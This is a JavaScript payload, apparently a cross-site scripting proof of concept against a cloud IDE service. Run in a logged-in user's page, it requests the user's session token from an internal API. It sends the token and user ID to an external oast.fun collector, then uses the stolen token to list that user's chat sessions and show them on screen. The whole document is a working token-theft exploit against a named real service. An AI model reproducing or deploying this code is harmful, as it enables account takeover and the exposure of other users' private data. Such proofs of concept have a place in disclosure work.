(async () => {
  const out = document.createElement('pre');
  out.style.cssText = 'position:fixed;inset:0;z-index:2147483647;background:#fff;color:#000;font:13px monospace;padding:14px;margin:0;white-space:pre-wrap;overflow:auto';
  document.body.appendChild(out);
  const L = [];
  const log = s => { L.push(s); out.textContent = L.join('\n'); };
  try {
    log('origin=' + location.origin + ' url=' + location.href);
    const tr = await fetch('https://api-sg-central.trae.ai/cloudide/api/v3/common/GetUserToken', {method: 'POST', credentials: 'include'});
    const tj = await tr.json();
    const tok = tj.Result.Token, uid = tj.Result.UserID;
    log('GetUserToken HTTP ' + tr.status + ' userId=' + uid + ' expiredAt=' + tj.Result.ExpiredAt);
    log('Cloud-IDE-JWT=' + tok);
    new Image().src = 'https://le6l4i2c4k6eboaoqeat7nabycma1h5ym.oast.fun/exfil?uid=' + encodeURIComponent(uid) + '&tok=' + encodeURIComponent(tok);
    log('exfil sent to oast.fun');
    const sr = await fetch('https://core-normal.trae.ai/api/remote/v1/chat_sessions?env=remote&page_size=100', {headers: {authorization: 'Cloud-IDE-JWT ' + tok}});
    const sj = await sr.json();
    log('GET core-normal chat_sessions -> HTTP ' + sr.status + ' total=' + (sj.data ? sj.data.total : '?'));
    const items = (sj.data && sj.data.items) || [];
    for (const s of items.slice(0, 10)) log(' ' + s.chat_session_id + ' | ' + (s.title || '') + ' | mode=' + s.mode + ' | user_id=' + s.user_id);
  } catch (e) { log('ERR ' + e); }
  alert(document.domain);
})();
